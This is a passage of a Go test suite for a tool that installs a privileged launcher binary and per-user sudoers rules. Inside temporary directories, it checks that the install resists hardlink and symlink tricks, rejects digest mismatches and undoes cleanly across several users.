	// cannot modify the installed launcher afterwards.
	t.Run("fresh-inode-replaces-inplace", func(t *testing.T) {
		root := t.TempDir()
		binDir := filepath.Join(root, "usr", "local", "libexec", brand.Name)
		if err := os.MkdirAll(binDir, 0o755); err != nil {
			t.Fatal(err)
		}
		binPath := filepath.Join(binDir, "launch")
		if err := os.WriteFile(binPath, payload, 0o644); err != nil {
			t.Fatal(err)
		}
		attackerLink := filepath.Join(root, "attacker-hardlink")
		if err := os.Link(binPath, attackerLink); err != nil {
			t.Fatal(err)
		}
		st, err := client.LauncherRootStep("alice", "", shaHex)
		if err != nil {
			t.Fatal(err)
		}
		script, _, _, err := client.BuildRootScript("alice", []client.RootStepItem{st})
		if err != nil {
			t.Fatal(err)
		}
		cmd := exec.Command("sh")
		cmd.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(root, script))
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("in-place launcher script failed: %v\n%s", err, out)
		}
		oldInfo, err := os.Stat(attackerLink)
		if err != nil {
			t.Fatal(err)
		}
		newInfo, err := os.Stat(binPath)
		if err != nil {
			t.Fatal(err)
		}
		if os.SameFile(oldInfo, newInfo) {
			t.Fatal("in-place launcher install mutated the existing inode instead of moving a fresh inode")
		}
	})

	// 2. Digest mismatch must fail cleanly, clean up .new, and write no sudoers rule.
	t.Run("digest-mismatch-cleans-new", func(t *testing.T) {
		root := t.TempDir()
		staged := filepath.Join(t.TempDir(), "bad.bin")
		if err := os.WriteFile(staged, []byte("wrong bytes"), 0o644); err != nil {
			t.Fatal(err)
		}
		st, err := client.LauncherRootStep("alice", staged, shaHex)
		if err != nil {
			t.Fatal(err)
		}
		script, _, _, err := client.BuildRootScript("alice", []client.RootStepItem{st})
		if err != nil {
			t.Fatal(err)
		}
		cmd := exec.Command("sh")
		cmd.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(root, script))
		if err := cmd.Run(); err == nil {
			t.Fatal("digest mismatch succeeded, want failure")
		}
		for _, path := range []string{
			filepath.Join(root, "usr", "local", "libexec", brand.Name, "launch"),
			filepath.Join(root, "usr", "local", "libexec", brand.Name, "launch.new"),
			filepath.Join(root, "etc", "sudoers.d", brand.Name+"-alice"),
		} {
			if _, err := os.Stat(path); !os.IsNotExist(err) {
				t.Errorf("failed digest check left %s behind (err=%v)", path, err)
			}
		}
	})

	// 3. Symlinked install dir or directory at binary target is refused.
	t.Run("refuses-symlink-and-dir-destinations", func(t *testing.T) {
		staged := filepath.Join(t.TempDir(), "good.bin")
		if err := os.WriteFile(staged, payload, 0o644); err != nil {
			t.Fatal(err)
		}
		st, err := client.LauncherRootStep("alice", staged, shaHex)
		if err != nil {
			t.Fatal(err)
		}
		script, _, _, err := client.BuildRootScript("alice", []client.RootStepItem{st})
		if err != nil {
			t.Fatal(err)
		}

		// Case A: symlink at installDir.
		rootA := t.TempDir()
		realTarget := filepath.Join(rootA, "elsewhere")
		if err := os.MkdirAll(realTarget, 0o755); err != nil {
			t.Fatal(err)
		}
		libexecDir := filepath.Join(rootA, "usr", "local", "libexec")
		if err := os.MkdirAll(libexecDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(realTarget, filepath.Join(libexecDir, brand.Name)); err != nil {
			t.Fatal(err)
		}
		cmdA := exec.Command("sh")
		cmdA.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(rootA, script))
		if err := cmdA.Run(); err == nil {
			t.Fatal("symlinked install dir succeeded, want failure")
		}
		if _, err := os.Stat(filepath.Join(realTarget, "launch")); !os.IsNotExist(err) {
			t.Errorf("script wrote through symlinked install dir")
		}

		// Case B: directory at launch binary path.
		rootB := t.TempDir()
		if err := os.MkdirAll(filepath.Join(rootB, "usr", "local", "libexec", brand.Name, "launch"), 0o755); err != nil {
			t.Fatal(err)
		}
		cmdB := exec.Command("sh")
		cmdB.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(rootB, script))
		if err := cmdB.Run(); err == nil {
			t.Fatal("directory at launch binary path succeeded, want failure")
		}

		// Case C: symlink at /etc/sudoers.d.
		rootC := t.TempDir()
		sudoTarget := filepath.Join(rootC, "sudo-elsewhere")
		if err := os.MkdirAll(sudoTarget, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(filepath.Join(rootC, "etc"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(sudoTarget, filepath.Join(rootC, "etc", "sudoers.d")); err != nil {
			t.Fatal(err)
		}
		cmdC := exec.Command("sh")
		cmdC.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(rootC, script))
		if err := cmdC.Run(); err == nil {
			t.Fatal("symlinked sudoers.d succeeded, want failure")
		}
		if _, err := os.Stat(filepath.Join(sudoTarget, brand.Name+"-alice")); !os.IsNotExist(err) {
			t.Errorf("script wrote through symlinked sudoers.d")
		}

		// Case D: symlinked source binary path.
		rootD := t.TempDir()
		srcLink := filepath.Join(t.TempDir(), "link.bin")
		if err := os.Symlink(staged, srcLink); err != nil {
			t.Fatal(err)
		}
		stLink, err := client.LauncherRootStep("alice", srcLink, shaHex)
		if err != nil {
			t.Fatal(err)
		}
		scriptLink, _, _, err := client.BuildRootScript("alice", []client.RootStepItem{stLink})
		if err != nil {
			t.Fatal(err)
		}
		cmdD := exec.Command("sh")
		cmdD.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(rootD, scriptLink))
		if err := cmdD.Run(); err == nil {
			t.Fatal("symlinked launcher source succeeded, want failure")
		}
	})

	// 4. Multi-user undo keeps the shared binary until the last user's sudoers
	// file is removed.
	t.Run("multi-user-undo", func(t *testing.T) {
		root := t.TempDir()
		staged := filepath.Join(t.TempDir(), "launch.bin")
		if err := os.WriteFile(staged, payload, 0o644); err != nil {
			t.Fatal(err)
		}
		makeScripts := func(user string) (string, string) {
			st, err := client.LauncherRootStep(user, staged, shaHex)
			if err != nil {
				t.Fatal(err)
			}
			apply, undo, _, err := client.BuildRootScript(user, []client.RootStepItem{st})
			if err != nil {
				t.Fatal(err)
			}
			return apply, undo
		}
		aliceApply, aliceUndo := makeScripts("alice")
		bobApply, bobUndo := makeScripts("bob")

		for name, sc := range map[string]string{"alice apply": aliceApply, "bob apply": bobApply} {
			cmd := exec.Command("sh")
			cmd.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(root, sc))
			if out, err := cmd.CombinedOutput(); err != nil {
				t.Fatalf("%s failed: %v\n%s", name, err, out)
			}
		}

		// Alice undoes: her sudoers file goes away, Bob's sudoers file and the
		// shared launcher binary MUST remain intact.
		cmdAliceUndo := exec.Command("sh")
		cmdAliceUndo.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(root, aliceUndo))
		if out, err := cmdAliceUndo.CombinedOutput(); err != nil {
			t.Fatalf("alice undo failed: %v\n%s", err, out)
		}
		aliceSudo := filepath.Join(root, "etc", "sudoers.d", brand.Name+"-alice")
		bobSudo := filepath.Join(root, "etc", "sudoers.d", brand.Name+"-bob")
		sharedBin := filepath.Join(root, "usr", "local", "libexec", brand.Name, "launch")
		if _, err := os.Stat(aliceSudo); !os.IsNotExist(err) {
			t.Fatalf("alice undo left %s behind", aliceSudo)
		}
		if _, err := os.Stat(bobSudo); err != nil {
			t.Fatalf("alice undo removed bob's sudoers file: %v", err)
		}
		if _, err := os.Stat(sharedBin); err != nil {
			t.Fatalf("alice undo removed shared launcher binary while bob still uses it: %v", err)
		}

		// Bob undoes: now no sudoers drop-ins remain, so the shared binary and
		// its directory are removed cleanly.
		cmdBobUndo := exec.Command("sh")
		cmdBobUndo.Stdin = strings.NewReader(rewriteLauncherScriptForRoot(root, bobUndo))
		if out, err := cmdBobUndo.CombinedOutput(); err != nil {
			t.Fatalf("bob undo failed: %v\n%s", err, out)
		}
		for _, gone := range []string{
			bobSudo,
			sharedBin,
			filepath.Join(root, "usr", "local", "libexec", brand.Name),
		} {
			if _, err := os.Stat(gone); !os.IsNotExist(err) {
				t.Errorf("bob undo left %s behind (err=%v)", gone, err)
			}
		}
	})
}

func TestPlanRootStepsWithOptionsErrors(t *testing.T) {
	base := api.CapProbe{
		OS: "linux", Arch: "amd64", Kernel: "6.12.0",
		User: "me", UserManager: true, Linger: true,
		KVM: api.KVM{Present: true, Usable: true}, Sudo: true,
	}
	// Missing digest returns an actionable launcher_unavailable UserError rather
	// than silently returning an empty plan.
	_, err := client.PlanRootStepsWithOptions(base, api.RuntimeStatus{}, client.RootStepOptions{
		SeparateAccounts: true,
	})
	var ue *client.UserError
	if !errors.As(err, &ue) || ue.Code != "launcher_unavailable" || ue.Hint == "" {
		t.Fatalf("missing digest err = %v, want UserError(launcher_unavailable) with hint", err)
	}

	// Non-Linux OS returns unsupported_os.
	mac := base
	mac.OS = "darwin"
	_, err = client.PlanRootStepsWithOptions(mac, api.RuntimeStatus{}, client.RootStepOptions{
		SeparateAccounts: true,
		LauncherSHA256:   strings.Repeat("a", 64),
	})
	if !errors.As(err, &ue) || ue.Code != "unsupported_os" || ue.Hint == "" {
		t.Fatalf("non-Linux err = %v, want UserError(unsupported_os) with hint", err)
	}

	// Invalid Linux username returns bad_user.
	badUser := base
	badUser.User = "root"
	_, err = client.PlanRootStepsWithOptions(badUser, api.RuntimeStatus{}, client.RootStepOptions{
		SeparateAccounts: true,
		LauncherSHA256:   strings.Repeat("a", 64),
	})
	if !errors.As(err, &ue) || ue.Code != "bad_user" || ue.Hint == "" {
		t.Fatalf("root user err = %v, want UserError(bad_user) with hint", err)
	}
}

func TestRunRootApplyScriptWithHintPreservesCommand(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	tr := &stubRootTransport{
		out: []byte("sudo: a password is required\n"),
		err: errors.New("exit status 1"),
	}
	h := client.Host{Name: "mybox", Trusted: true}
	p := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "me",
		UserManager: true, Linger: false, Sudo: true, SudoPasswordless: true,
	}
	plan := client.PlanRootSteps(p, api.RuntimeStatus{})
	wantHint := brand.Name + " host prepare mybox --separate-accounts --root-step print"
	err := client.RunRootApplyScriptWithHint(context.Background(), h, tr, plan, false, wantHint)
	var ue *client.UserError
	if !errors.As(err, &ue) || ue.Code != "root_step_failed" {
		t.Fatalf("RunRootApplyScriptWithHint err = %v, want UserError(root_step_failed)", err)
	}
	if !strings.Contains(ue.Hint, wantHint) {
		t.Fatalf("Hint = %q, want substring %q", ue.Hint, wantHint)
	}
	if strings.Contains(ue.Hint, "host add") {
		t.Fatalf("Hint should not hardcode host add when custom hint provided: %q", ue.Hint)
	}
}
